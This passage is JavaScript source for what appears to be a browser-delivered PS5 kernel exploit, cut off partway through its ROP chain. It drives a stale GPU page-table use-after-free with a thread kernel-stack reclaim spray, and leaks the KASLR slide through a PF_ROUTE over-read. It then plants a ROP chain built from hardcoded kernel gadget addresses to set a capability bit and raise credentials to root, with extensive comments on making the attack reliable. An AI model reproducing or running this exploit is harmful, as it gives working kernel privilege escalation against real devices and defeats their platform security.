// FILE-SLAB KERNEL RECLAIM (Phase 3). STATIC BATCH.
// R4: the freed GPU-mapped shm pages return to the container-0 buddy free list (object is sub-2MB,
// so no reservation forms). open()->struct file order-0 slab allocs draw container-0 pages too, so
// they CAN land on a freed page. Prior PAT failures were pure HIT RATE (4 pages vs 16GB pool +
// buddy coalescing). R4 fix: "free many GPU-mapped pages and spray many slabs." Here: 64 freed
// pages + 250 file allocs, GPU-read all 64 pages, scan for file.f_ops (0xffffffff8... at +0x8).
// struct file: f_ops@0x8 (kernel .data = KASLR), f_cred@0x10 (ucred* = cap-62 path).

function u32(x) { return x >>> 0; }
function pm4_type3_header(opcode, count) {
  return u32(((1 & 1) << 1) | ((opcode & 0xff) << 8) | (((count - 1) & 0x3fff) << 16) | ((3 & 3) << 30));
}
function dma_data_header() { return u32((2 << 13) | (1 << 15) | (2 << 25) | (1 << 27) | (1 << 31)); }

const MAP_ANON = MAP_ANONYMOUS;
const SHM_ANON = 0x1;
const SYS_SHM_OPEN = 0x1e2, SYS_MLOCK = 0xcb;
const COPY_FD_MAX = 0x1000;   // socketpair plant copy (shm pread/pwrite STALLED on-console; UNIX sockets are synchronous, bind-free). AF_UNIX/SOCK_STREAM come from core.js; SYSCALL.socketpair exists there too.
let COPY_FDS = null;    // {rfd,wfd} resolved once by poc_copy_resolve (between pass 2 and 3); null => no copy/plant/wake => safe-ABORT
let COPY_RSV = 0;       // arena buf for socketpair()'s int rsv[2] copyout (rfd,wfd); filled by the BATCH1 socketpair, read by poc_copy_resolve
let COPY_SCRATCH = 0;   // arena buf (0x500) prefilled with the ENTRY/BODY restore-frame image; shipped to WBUF by the BATCH2 copy
let WBUF_LANDED = false; // set by poc_wbuf_verify (between pass 3 and 4): true iff the BATCH2 socketpair copyout to WBUF landed (WBUF[0]==ENTRY[0] && COPYLEN==0x500)
let BODY_LANDED = false; // set by poc_body_verify (between pass 3 and 4): true iff the BATCH2 BODY probe-plant landed at C (post-plant GPU re-read) AND the frame is still the same parked frame
let BODY_CHK = [];       // [[DST offset, want]] sampled by poc_run2 from the PATCHED body image (cells 0,1,2 + tail); compared against the post-plant re-read by poc_body_verify
let FIRE_S = 0n;         // this fire's frame base S as used for the WBUF patches; re-checked at the live gate (rbp must still read S+0x78)
const BODYCHK_SENTINEL = 0xB0D1B0D1B0D1B0D1n;  // pre-plant witness scrub of the sampled DST cells: survives iff the GPU re-read never landed
const BODYGATE = true;   // live BODY-landed gate (BATCH2 probe-plant + re-read, BATCH3 abort). false => old behaviour (BODY_LANDED inherits WBUF_LANDED)
const PROT_RW = 0x1 | 0x2, GPU_R = 0x10, GPU_W = 0x20;

const SZ = 0x40000;        // 16x 16KB pages: free MANY order-0 LIFO-head targets so the pool wins >=1 over the bg thread (ReclaimRace). 0x40000 < 0xF0000 DST->P gap, 1MB buffer spacing => no overlap.
const DMALEN = 0x40000;    // GPU-read all 16 freed pages; locate scans all for the pri=0x104c+cpipe frame
const RECLAIM = 64;        // kstack reclaim spray count (fire pass only); proven cap-62-read value.
// DETECTED pipe rfd: each leak reads the real rfd (store_abs'd ->RFD) and persists it to localStorage('ps5rfd');
// the fire reads it back so the park select()s on the real rfd and the wake write()s the real wfd(=rfd+1). The
// fd number is NOT stable (WebKit's own fd table shifts it: seen 8 and 9), so NEVER hardcode it. Default 9 only
// seeds the very first leak before the real value is known (any pipe-end fd is a valid park target).
const _LS_RFD = (typeof localStorage !== 'undefined' && localStorage) ? localStorage.getItem('ps5rfd') : null;
const PIPEFD = (_LS_RFD && /^\d+$/.test(_LS_RFD)) ? Number(_LS_RFD) : 9;   // park select(PIPEFD); wake write(PIPEFD+1=wfd)
const RFD = 0x600400100n;  // store_abs slot for the pipe read fd (DIAG2 page, unused region)
const COPYLEN = 0x600400200n; // store_abs slot for the Route-B copy recvfrom rax (bytes landed in WBUF); poc_run2's plant-landed gate requires ==0x500
const TERMTEST = true;     // FIRE with swarm fixes: dropped SF+0x08 driver-magic corruption + re-park (no thr_exit storm) => should survive w/o hard-lock
const NOWAKE = false;      // (dry-run via FORCELEAK leak-only measure instead: NOWAKE still PLANTS a stale ROP into a live frame => teardown-wake panic)
const CAP62_ON = true;     // set cap-62 bit in-kernel
// SELF-HEALING slide via localStorage (it SURVIVES the Circle->Cross re-entry a fresh heap needs; sessionStorage
// does NOT). No stored slide => SLIDE=0n => LEAK pass (spray+GPU-read, NO plant/wake) that stores the freshly-
// leaked slide; next load reads it => FIRE. CLEANUP: poc_run clears localStorage the instant a fire is actually
// attempted (good calibration), so a hard-lock can never leave a stale slide to re-fire after a reboot - every
// fire is preceded by a fresh same-boot leak. (full static RA = 0xffffffff80e32b24)
const FORCELEAK = false;   // FIRE (clean mem + §6.1 fix): expect no panic; need completion to ROOT. slide 0x5a96c8f0 banked.
if (FORCELEAK) { try { if (typeof localStorage !== 'undefined' && localStorage) localStorage.removeItem('ps5slide'); } catch (e) {} }
const _LS = (!FORCELEAK && typeof localStorage !== 'undefined' && localStorage) ? localStorage.getItem('ps5slide') : null;
const SLIDE_HARDCODE = 0n;                // 0 => use F12-via-localStorage (reboot-safe: FORCELEAK=true refreshes K)
const SLIDE = SLIDE_HARDCODE !== 0n ? SLIDE_HARDCODE : (_LS ? BigInt(_LS) : 0n);  // nonzero => FIRE with this (same-boot) slide
const DOFIRE = SLIDE !== 0n;   // fire only once a same-boot slide is banked (leak pass => SLIDE=0 => no fire)
// Approach-A cap-62 + lock-teardown gadgets (static VA; running = +SLIDE). From TermFix/finding-cap62-rop.md.
const GPC = 0xffffffff804993ban;    // pop rcx ; ret
const GADD = 0xffffffff80b67b0dn;   // add rax,rcx ; ret
const GDEREF = 0xffffffff8063310fn; // mov rax,[rax] ; ret
const GOR = 0xffffffff80a19154n;    // or qword [rax],rcx ; ret
const GST = 0xffffffff8058ea87n;    // mov qword [rax+0x60],rcx ; ret
// --- clean-resume pivot gadgets (CleanResume RE; resume into kernel _sleep @0x80e4710c = its own mtx_unlock+IF restore) ---
const G_LEARAX = 0xffffffff80459440n; // lea rax,[rsp+8] ; ret        (rsp-relative base, no baked VA)
const BODY0 = G_LEARAX; // active body's FIRST cell (unslid): the ROOT StableEpilogue body starts with G_LEARAX. MUST match BODY[0] or the plant check false-negatives.
const G_POPRSP = 0xffffffff8049974an; // pop rsp ; ret  (literal-C pivot: rsp<-[S+0x38]=C, leaves [S+0x50]/[S+0x58] PRISTINE)
const G_POPRAX = 0xffffffff80498da9n; // pop rax ; ret                (eax=0 normal-wake return value)
const LATEGPUW = true;     // ESCAPE: add GPU_W via a SEPARATE mprotect AFTER reclaim => attr-only (gvmsw_set_attr),
                           // stale PTE preserved + writable, page stays freed/reclaimed (finding-gpuw-taint-mechanism)
// PROVEN GPU-mappable layout (Phase 1/2): 0x600xxxxxx, 1MB apart (fits SZ=0x10000).
const CMD = 0x600000000n, DST = 0x600010000n, P = 0x600100000n, FILL = 0x600200000n, DIAG = 0x600300000n;
const DIAG2 = 0x600400000n;  // thr_new return code capture
const CPORT = 0xBEEF;        // 127.0.0.1:CPORT self-loopback datagram port for the Route-B arena->WBUF plant copy (single rax-fd carrier)
const WBUF = 0x600500000n;   // GPU-mapped source for the DMA-WRITE sentinel
const CMDW = 0x600600000n;   // separate IB/packet buffer for the write submit (avoid clobber)
const CMDW2 = 0x600800000n;  // separate IB/packet buffer for the C-body DMA-write submit
const TSBUF = 0x600a00000n;  // timespec for post-wake nanosleep (let the woken ROP land cap-62)
const RTREPLY = 0x600b00000n; // F12 PF_ROUTE RTM_GET reply buffer (recvfrom dst; poc_main reads r15 for the slide)
// F12 deterministic KASLR-slide leak (PF_ROUTE RTM_GET over-read in rt_msg2; no reclaim). r15 leaks
// &__stack_chk_guard+slide at reply[author+0xa8] => slide = that - GUARD_UNSLID.
const AF_ROUTE = 17, SOCK_RAW_L = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST_F = 0x1, RTA_GENMASK_F = 0x8, RTA_AUTHOR_F = 0x40, RTM_HDR_F = 0x98;
const SO_USELOOPBACK = 0x40, MSG_DONTWAIT_F = 0x80, SOL_SOCKET_F = 0xffff, AF_INET_F = 2, AF_INET6_F = 28;
const SYS_RECVFROM = 0x1d;
const GUARD_UNSLID = 0xffffffff83b5fa20n; // 14.00 &__stack_chk_guard, re-derived on-console (r15 - frame_slide); 14.22 ELF has it at 0x83b5c310 (moved +0x3710 on 14.00 - the unproven-RVA-shift warning, now measured)
const WOFF = 0x34b8n;        // page3 +0x4b8: the cpu_switch-return saved-RIP (0x8c45f414) => RIP control on wake
const PAT = 0x4141414141414141n;
// Per-fire placeholders: poc_run2 scans the WBUF body for these magics and patches them to this reclaim's kstack VAs (all RAW, never +SLIDE).
const C_MAGIC = 0xC0C0C0C0C0C0C0C0n;      // placeholder for the per-fire body kstack VA C=S-0x400 (poc_run2 patches it: S=DST[0x34e0]-0x78 [K=0x78, FrameK1/K2 convergent], C=S-0x400)
// StableEpilogue 2026-12-17 (spec §2): per-fire placeholders for the 11-qword window restore + clean resume at 0x80e32b24.
// poc_run2 reads the pristine window originals from THIS reclaim's pre-plant GPU-read frame (DST[0x34e8..0x3538]) and the
// frame base S, then overwrites these magics in the WBUF body BEFORE the GPU plant copies WBUF->C. All RAW (never +SLIDE).
const SVA_MAGIC = 0x5A5A5A5A5A5A5A5An;      // -> S_VA (resume: pop rsp<-S; ret pops PRISTINE [S]=0x80e32b24+slide => rsp=S+8)
const SVA_M30_MAGIC = 0x5A305A305A305A30n;  // -> S_VA-0x30 (11-qword restore base; GST writes [rax+0x60], rax walks +8)
const SAVED_BASE = 0x5AED000000000000n;     // SAVEDk = (SAVED_BASE | k) -> DST[0x34e8 + 8*k] = pristine [S+0x30+8*k], k=0..10 inclusive

// Between-pass resolve (called from boot.js AFTER BATCH1 fires, BEFORE poc_run2 builds BATCH2). BATCH1's prepended
// socketpair() copied rfd/wfd into COPY_RSV; read them back via the arbitrary-read primitive and validate into
// COPY_FDS. NO native_call -- any native_call before BATCH2 is a dead end (cold pre-loop = CAL crash; warm mid-pass-2
// re-arms the live pivot = hard crash). On failure COPY_FDS stays null => poc_run2 emits no copy/plant/wake (safe MISS).
function poc_copy_resolve() {
  if (!DOFIRE) return;
  if (COPY_FDS !== null) return;       // one-shot
  if (!COPY_RSV) { beacon('COPYFDS', 'resolve: COPY_RSV unset => COPY_FDS=null => safe-ABORT'); flush_beacons(); return; }
  const rfd = u32(read32(Number(COPY_RSV))), wfd = u32(read32(Number(COPY_RSV) + 4));   // socketpair copyout (malloc zeroes => 0/0 on fail)
  if (rfd !== wfd && rfd > 2 && rfd < COPY_FD_MAX && wfd > 2 && wfd < COPY_FD_MAX) {
    COPY_FDS = { rfd: rfd, wfd: wfd };
    beacon('COPYFDS', 'socketpair OK rfd=' + rfd + ' wfd=' + wfd); flush_beacons();
    return;
  }
  beacon('COPYFDS', 'resolve FAILED rfd=' + rfd + ' wfd=' + wfd + ' => COPY_FDS=null => safe-ABORT (no zero-fire)'); flush_beacons();
}

function poc_run() {
  // GRIND MODE: re-park makes a miss SAFE (no hard-lock), and the SELFHEAL guard already warns on a stale slide,
  // so DON'T clear the slide on fire => it persists across Circle->Cross re-entries => every press is a fresh-heap
  // FIRE attempt (no re-leak needed). On reboot the slide mismatches => guard warns (stale fire is safe anyway).
  // if (DOFIRE) { try { localStorage.removeItem('ps5slide'); } catch (e) {} }  // disabled for grind
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });

  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const ibd = malloc(16); write32(ibd + 0x0, 0xc0023f00); write64(ibd + 0x4, CMD); write32(ibd + 0xc, 7);
  const arg = malloc(16); write32(arg + 0x0, 0); write32(arg + 0x4, 1); write64(arg + 0x8, BigInt(ibd));
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());

  const c = [];
  // small GPU buffers (CMD only needs the IB; mapped SZ-sized for simplicity, well-separated)
  c.push(sc(SYSCALL.mmap, [CMD, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DST, SZ, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DIAG, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DIAG2, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  // TSBUF timespec: post-wake resume dwell (TERMTEST) AND the post-spray settle (all paths need parked kstacks).
  c.push(sc(SYSCALL.mmap, [TSBUF, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [RTREPLY, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));  // every load (F12 slide + heap groom)
  // ROOT PROOF: baseline getuid BEFORE the fire (expect the non-zero WebProcess sandbox uid) -> DIAG+0x810
  if (TERMTEST && DOFIRE) c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x810n] }));
  // SEED proof-slot sentinels in BATCH1 (always runs). BATCH2 (CLEAN only) overwrites with the real getuid/cap62.
  // On a gate=MISS, BATCH2 is skipped => the sentinel SURVIVES => we can tell a MISS apart from a real zero
  // (DIAG is MAP_ANON/fresh-zeroed each load, so without this a MISS reads 0 == a false "root/cap62-set").
  if (TERMTEST && DOFIRE) { c.push(st(DIAG + 0x808n, 0x11111111n)); c.push(st(DIAG + 0x818n, 0x22222222n)); }
  {   // GPU-write source (WBUF) + packet buffers (CMDW/CMDW2) for the fire plant
    c.push(sc(SYSCALL.mmap, [WBUF, 0x4000, PROT_RW | GPU_R, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW2, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  }
  c.push(sc(SYSCALL.open, [(() => { const d = malloc(16); write_string(d, '/dev/null'); return d; })(), 0, 0], { store_abs: [DIAG] }));
  // COPY-FD SOURCE: a NORMAL socketpair() in the BATCH1 chain (no native_call). AF_UNIX/SOCK_STREAM are synchronous
  // sockbuf copies; the two fds copyout to COPY_RSV[0]/[1]. Placed before the shm free/reclaim so its socket/mbuf
  // allocs cannot perturb the order-0 page reclaim. poc_copy_resolve() reads the fds between pass 2 and pass 3.
  if (TERMTEST && DOFIRE) {
    COPY_RSV = COPY_RSV || malloc(8);
    c.push(sc(SYSCALL.socketpair, [AF_UNIX, SOCK_STREAM, 0, COPY_RSV]));
  }

  // F12 slide leak, run EVERY load: gives the deterministic slide AND its socket/write/recvfrom allocs groom
  // the kernel heap before the spray (the leak pass's ~40% clean vs the fire's ~0% traced to this difference).
  {
    const dF = RTM_HDR_F, gF = dF + 0x10, auF = gF + 0x100, msglenF = auF + 0x100;
    const msgF = malloc(msglenF);
    for (let i = 0; i < msglenF; i += 8) write64(msgF + i, 0n);
    write8(msgF + 0x00, msglenF & 0xff); write8(msgF + 0x01, (msglenF >> 8) & 0xff); write8(msgF + 0x02, RTM_VERSION); write8(msgF + 0x03, RTM_GET);
    write32(msgF + 0x0c, RTA_DST_F | RTA_GENMASK_F | RTA_AUTHOR_F); write32(msgF + 0x14, 0x13371337);
    write8(msgF + dF, 0x10); write8(msgF + dF + 1, AF_INET_F); write32(msgF + dF + 4, 0x0100007f);  // DST=127.0.0.1
    write8(msgF + gF, 0xff); write8(msgF + auF, 0xff); write8(msgF + auF + 1, AF_INET6_F);           // AUTHOR len=0xff => over-read
    const oneF = malloc(4); write32(oneF, 1);
    const tsF = malloc(0x10); write64(tsF, 0n); write64(tsF + 8, 2000000n);
    const fsockF = sc(SYSCALL.socket, [AF_ROUTE, SOCK_RAW_L, 0]);
    const foptF = sc(SYSCALL.setsockopt, [0, SOL_SOCKET_F, SO_USELOOPBACK, oneF, 4]);
    const fwrF = sc(SYSCALL.write, [0, msgF, msglenF]);
    const fnapF = sc(SYSCALL.nanosleep, [tsF, 0]);
    const frdF = sc(SYS_RECVFROM, [0, RTREPLY, 0x800, MSG_DONTWAIT_F, 0, 0]);
    fsockF.forward = [{ to: foptF, arg: 0 }, { to: fwrF, arg: 0 }, { to: frdF, arg: 0 }];
    c.push(fsockF, foptF, fwrF, fnapF, frdF);
  }

  // ROUTE B (OOM FIX 2026-12-17, fd-handling corrected): materialize the ENTRY/BODY plant into WBUF with 4 syscalls
  // instead of ~96 store_rax st(). write64 CANNOT reach WBUF (outside the stage arena => stage_offset() throws), so
  // the plant is pre-built into an in-arena scratch via FREE write64 DataView writes (0 syscalls; done later in the
  // CLEAN RESUME block) and shipped scratch->WBUF through a SELF-ADDRESSED UDP loopback datagram — the SAME proven
  // single-rax-fd carrier dce_errnopipe.js uses. WHY NOT A PIPE: pipe() returns rfd in rax / wfd in rdx, the forward
  // machinery only propagates rax, and there is NO rdx->rax gadget in the target set; the wfd=PIPEFD+1 CONSTANT is
  // unreliable (the leak pass is fire-gated so it never freshens ps5rfd) => write(PIPEFD+1,..) missed, the pipe
  // stayed empty, and the blocking read(rfd,..) HUNG (Main's on-console repro). A UDP socket is ONE rw fd: socket()'s
  // rax forwards (runtime-exact) into bind+sendto+recvfrom arg0, so NO fd constant is ever assumed. sendto(self) +
  // MSG_DONTWAIT recvfrom => loopback delivers synchronously (errnopipe proved it) and the recv can NEVER block.
  // Placed BEFORE the page free so its socket/mbuf allocs cannot perturb the reclaim. scratch filled in CLEAN RESUME.
  // Allocate the plant-image scratch in BATCH1 (persists in the arena); the ENTRY/BODY restore frame is write64'd into
  // it below. The arena->WBUF copy itself moves to BATCH2 (poc_run2) because the socketpair fds are not known until
  // poc_copy_resolve runs between pass 2 and pass 3.
  if (TERMTEST && DOFIRE) {
    COPY_SCRATCH = COPY_SCRATCH || malloc(0x500);
  }

  // stale-PTE setup over 64 pages
  const ftrunc1 = sc(SYSCALL.ftruncate, [0, SZ]);
  const fillmap = sc(SYSCALL.mmap, [FILL, SZ, PROT_RW, MAP_SHARED | MAP_FIXED, 0, 0]);
  const victim  = sc(SYSCALL.mmap, [P, SZ, 0x1 | GPU_R, MAP_PRIVATE | MAP_FIXED, 0, 0]);
  const ftrunc0 = sc(SYSCALL.ftruncate, [0, 0]);
  const closefd = sc(SYSCALL.close, [0]);
  const shmfwd = [{ to: ftrunc1, arg: 0 }, { to: fillmap, arg: 4 }, { to: victim, arg: 4 }];
  shmfwd.push({ to: ftrunc0, arg: 0 }, { to: closefd, arg: 0 });
  c.push(sc(SYS_SHM_OPEN, [SHM_ANON, O_RDWR, 0], { forward: shmfwd }));
  c.push(ftrunc1); c.push(fillmap);
  // Per-page PAT sentinel (16 pages): disambiguates GPU-read-works-but-no-reclaim (PAT) from
  // GPU-not-reading (ZERO) from file-slab reclaim (kernel pointers).
  for (let o = 0n; o < BigInt(SZ); o += 0x1000n) c.push(st(FILL + o, PAT));
  /*KSTACKSENTINEL*/
  c.push(victim);
  c.push(sc(SYS_MLOCK, [P, SZ]));
  c.push(sc(SYSCALL.mprotect, [P, SZ, PROT_RW | GPU_R]));   // COW -> stale GPU PTE on all pages
  c.push(ftrunc0);                                          // free the shm page(s) -> order-0 LIFO freelist HEAD
  // RECLAIM-FIRST (ReclaimRace): the just-freed page is inserted at the order-0 LIFO freelist HEAD
  // (vm_page free sink 0x80db3860 -> buddy insert pmap_page_link_into_bucket 0x8081dc90: a lone page whose buddy is
  // in-use does NOT coalesce; it links at bucket head). The NEXT order-0 grab ANYWHERE in the system pops that head
  // (vm_thread_new 0x80743450 -> vm_page_grab 0x80db7990 -> vm_page_alloc_container_pindex 0x80db4a40, kstack_pages=1,
  // one 0x4000 page). The kstack_cache is already drained (cnt 0x837c9dd0 > cap 0x81d11d40 => exits DISPOSE not refill),
  // so our pool thr_new do FRESH grabs. They MUST be the first grab: spray them here with ZERO intervening syscalls,
  // before munmap/closefd (and the scheduler yields they take) let a kern_select bg thread pop the head first.
  // cleanup AFTER we won the page (insurance; object sub-2MB so likely already buddy): drop fd + FILL shared mapping.
  // do NOT munmap wired victim P: vm_map_unwire_range calls gbase_gvmsw_unmap -> would tear stale PTE.
  c.push(sc(SYSCALL.munmap, [FILL, SZ]));
  c.push(closefd);
  // KSTACK RECLAIM: spray thr_new (0x1c7). Each new thread's kernel stack is allocated by
  // vm_thread_new -> vm_page_grab(container-0 kstack obj, pool 0) == the SAME pool-0 signature that
  // MAP_SHARED anon (QAT) reclaimed. Threads park ALIVE across the GPU read; their kstacks hold saved
  // kernel return addresses (KASLR) + ucred/trapframe pointers. rtp=0 skips all priv checks.
  // Park = BLOCKING select(0,NULL,NULL,NULL,NULL) (0x5d): thread blocks forever in-kernel, NO CPU spin,
  // NO fault, kstack holds the select syscall frame (kernel return addrs). Child ROP chain at park+0x80
  // (shared, read-only). rdi=arg=0 (nfds=0); set rax/rsi/rdx/rcx/r8=0 (NULL sets + NULL timeout).
  // RET-SLED park: tf_rsp lands near stack_base+stack_size with unknown kernel alignment/-8, so fill a
  // wide region with t.ret; wherever RSP lands it slides UP to the select chain at park+0x200.
  // pipe-wake setup is FIRE-ONLY. Recon parks block forever (no wake needed), so it avoids the pipe/dup2
  // and the pipe-select chain entirely => identical to the proven known-good recon park.
  if (TERMTEST && DOFIRE) {   // OOM FIX: the owned park-pipe is FIRE-ONLY; the leak pass makes no pipe (no un-owned-pipe read starvation)
    // old pipe() (0x2a) returns rfd(rax)/wfd(rdx). NO dup2: dup2(rfd,100)=EBADF (sandbox rejects high fds),
    // which corrupts the shared park. Park threads select directly on rfd (= PIPEFD, observed stable at 8);
    // store_abs rfd->RFD so the wake writes wfd(=rfd+1) to wake all parked threads.
    c.push(sc(SYSCALL.pipe, [], { store_abs: [RFD] }));
  }

  const t2 = native_context.targets;
  const park = malloc(0x400);
  for (let a = park + 0x40; a < park + 0x200; a += 8) write64(a, BigInt(t2.ret));  // ret-sled
  let k = park + 0x200;
  const push = (v) => { write64(k, v); k += 8; };
  if (TERMTEST && DOFIRE) {
    // PIPE-WAKE park: select(PIPEFD+1, &readset{PIPEFD}, 0,0, NULL) blocks until PIPEFD readable.
    // The wake write()s the pipe => all parked threads' select() returns. The hijacked one runs its ROP; the
    // others RE-PARK via select(0,NULL..) (block forever) instead of thr_exit. WakeReclaimHazard: mass thr_exit =>
    // 127 kstack-dispose => 127 all-core TLB-shootdown rendezvous; an imperfect-resume IF-off core can't ACK => freeze.
    // Re-parking removes the storm entirely, so even an imperfect resume degrades to one hung thread, not a hard-lock.
    const readset = park + 0x320;
    for (let o = 0; o < 128; o += 8) write64(readset + o, 0n);
    write64(readset + (PIPEFD >> 6) * 8, 1n << BigInt(PIPEFD & 63));   // set the PIPEFD bit
    push(BigInt(t2.pop_rdi)); push(BigInt(PIPEFD + 1));                // nfds
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(BigInt(readset));                  // &readset
    push(BigInt(t2.pop_rdx)); push(0n);
    push(BigInt(t2.pop_rcx)); push(0n);
    push(BigInt(t2.pop_r8));  push(0n);                               // NULL timeout
    push(BigInt(t2.syscall_wrapper));
    push(BigInt(t2.pop_rdi)); push(0n);                              // post-wake RE-PARK: select(0,NULL,NULL,NULL,NULL)
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));          // blocks forever => thread stays alive, NEVER exits
    push(BigInt(t2.pop_rsi)); push(0n);                             // readfds=NULL
    push(BigInt(t2.pop_rdx)); push(0n);                             // writefds=NULL
    push(BigInt(t2.pop_rcx)); push(0n);                             // exceptfds=NULL
    push(BigInt(t2.pop_r8));  push(0n);                             // timeout=NULL
    push(BigInt(t2.syscall_wrapper));
  } else {
    // KNOWN-GOOD recon park: select(0, NULL, NULL, NULL, NULL) blocks in-kernel forever (no callout, no
    // readset, no wake) => kstack holds the select frame for the GPU-read. Proven reclaim path.
    push(BigInt(t2.pop_rdi)); push(0n);                              // nfds=0
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(0n);                             // readfds=NULL
    push(BigInt(t2.pop_rdx)); push(0n);                             // writefds=NULL
    push(BigInt(t2.pop_rcx)); push(0n);                             // exceptfds=NULL
    push(BigInt(t2.pop_r8));  push(0n);                             // timeout=NULL
    push(BigInt(t2.syscall_wrapper));
  }
  const tp = malloc(0x68);
  for (let o = 0; o < 0x68; o += 8) write64(tp + o, 0n);
  write64(tp + 0x00, BigInt(t2.ret));              // start_func = ret -> slides the sled to the chain
  write64(tp + 0x10, BigInt(park));                // stack_base
  write64(tp + 0x18, 0x80n);                       // stack_size => RSP ~ park+0x80 (in the sled)
  write64(tp + 0x20, BigInt(park));                // tls_base -> mapped page (avoid %fs=0 fault)
  write64(tp + 0x28, 0x400n);                      // tls_size
  // KSTACK RECLAIM SPRAY — FIRE-ONLY (OOM FIX): the 192-thread kstack reclaim spray runs ONLY on the fire pass.
  // On the leak pass (DOFIRE=false) the F12 slide is reclaim-free, so sparing the spray + the owned-pipe park (above)
  // avoids the un-owned-pipe read starvation + reclaim pressure that made the UIProcess OOM-kill the WebProcess.
  // arg(0x08)=0 => rdi=0=nfds; rtp(0x48)=0 skips priv; child/parent_tid=0 (no writeback)
  if (DOFIRE) for (let i = 0; i < RECLAIM; i++) c.push(sc(SYSCALL.thr_new, [tp, 0x68], i === 0 ? { store_abs: [DIAG2] } : undefined));

  // SETTLE (FIRE-ONLY): the reclaim-spray threads must be SCHEDULED and BLOCK in select() before the GPU read/plant
  // reads their kstack frame; without this dwell the read races a thread mid-entry => partial frame => fire panic.
  // The leak pass sprays nothing, so it needs no settle.
  if (DOFIRE) {
    c.push(st(TSBUF + 0x00n, 0n));
    c.push(st(TSBUF + 0x08n, 100000000n));
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
  }

  // ESCAPE: now the page is freed + kstack-reclaimed. Flip GPU_W into the (already CPU-writable,
  // already GPU-wired) entry via a SEPARATE mprotect => routes to gbase_gvmsw_set_attr (attr-only):
  // no re-wire, no gvmsw remap, stale phys preserved => the stale GPU PTE becomes WRITABLE onto the kstack.
  if (LATEGPUW && TERMTEST && DOFIRE) c.push(sc(SYSCALL.mprotect, [P, SZ, PROT_RW | GPU_R | GPU_W]));  // attr-only => writable stale PTE; the plant runs in BATCH2 (poc_run2) a full pass later (set_attr needs a pass to propagate).

  // Phase 4a: GPU-DMA-READ P->DST (read submit). PLANT-GATE SPLIT: BATCH1 reads only; the ENTRY/BODY plant
  // submits run in BATCH2 (poc_run2) on the CLEAN gate.
  const ioc  = sc(SYSCALL.ioctl, [0, 0xc0108102, arg]);    // read submit (CMD)
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: ioc, arg: 0 }] }));
  if (TERMTEST && DOFIRE) {
    // CLEAN RESUME (CleanResume RE, verified 14.22): cap-62 RMW in scratch C (=S-0x400), then resume into
    // the kernel's own _sleep teardown at [S+0x80]=0x80e4710c (does mtx_unlock_spin + spinlock_exit popfq =>
    // releases the tdq mutex AND restores IF). Our chain touches NO lock/critnest/IF; no spin; process lives.
    // Two DMA writes (skip [S..S+0x28], which hold cpu_switch-RA/rbx/r14/TD/rbp and must stay intact):
    //   (1) ENTRY PIVOT -> [S+0x30..0x60]: rsp-relative down-pivot into C (no baked kstack VA).
    //   (2) C BODY -> [C..C+0xB8]: G0->TD, cap-62 RMW, set rbp=S+0x78 + eax=0, resume at 0x80e4710c.
    // [S+0x50/58] clobbered (saved rbx/r12 - don't-care); [S+0x60..0x78] PRISTINE (saved r13/r14/r15/rbp);
    // [S+0x80..] untouched. RESUME FIX 2026-12-16: the OLD entry clobbered the WHOLE [S+0x50..0x78] and
    // force-resumed straight to [S+0x80], SKIPPING sleepq_catch_signals' epilogue (0x80e473bd) that restores
    // r13/r14/r15. The select caller 0x8094c69d then did `mov rax,[r13+0x08]` on a garbage r13 => HARD-LOCK
    // (confirmed: every reclaim-HIT fire hung; every MISS survived). Fix: a 6-cell entry that touches only
    // [S+0x50]/[0x58] (rbx is re-restored by the wrapper's own epilogue; no reachable caller needs r12), and
    // a BODY tail that bounces through the REAL epilogue so the kernel restores r13/r14/r15 from the pristine
    // save slots itself.
    const g = (v) => v + SLIDE;
    const ENTRY = [
      // LITERAL-C pivot (FrameK1/K2 K=0x78 + PivotDesign): mi_switch ret pops [S+0x30]=G_POPRSP; pop rsp<-[S+0x38]=C;
      // ret<-[C]=BODY[0] => rsp=C+8 at BODY[0]. Clobbers ONLY [S+0x30]/[S+0x38] (dead F-locals); [S+0x50]/[S+0x58] stay
      // PRISTINE (= the hijacked thread's own saved rbx/r12 seltd-ptr => seltdwait deref SAFE). C patched by poc_run2.
      g(G_POPRSP),                             // [S+0x30] pop rsp <- [S+0x38]=C
      C_MAGIC,                                 // [S+0x38] = C (= S-0x400, patched per-fire by poc_run2)
    ];                                         // => rsp=C+8 at BODY[0]; [S+0x40..0x58] PRISTINE (dead locals + saved rbx/r12)
    const BODY = [
      // === ClobberRestoreImpl 2026-12-14: td_oncpu LANDMINE FIX REVERTED + ucred elevation + [S+0x50]/[S+0x58] restore ===
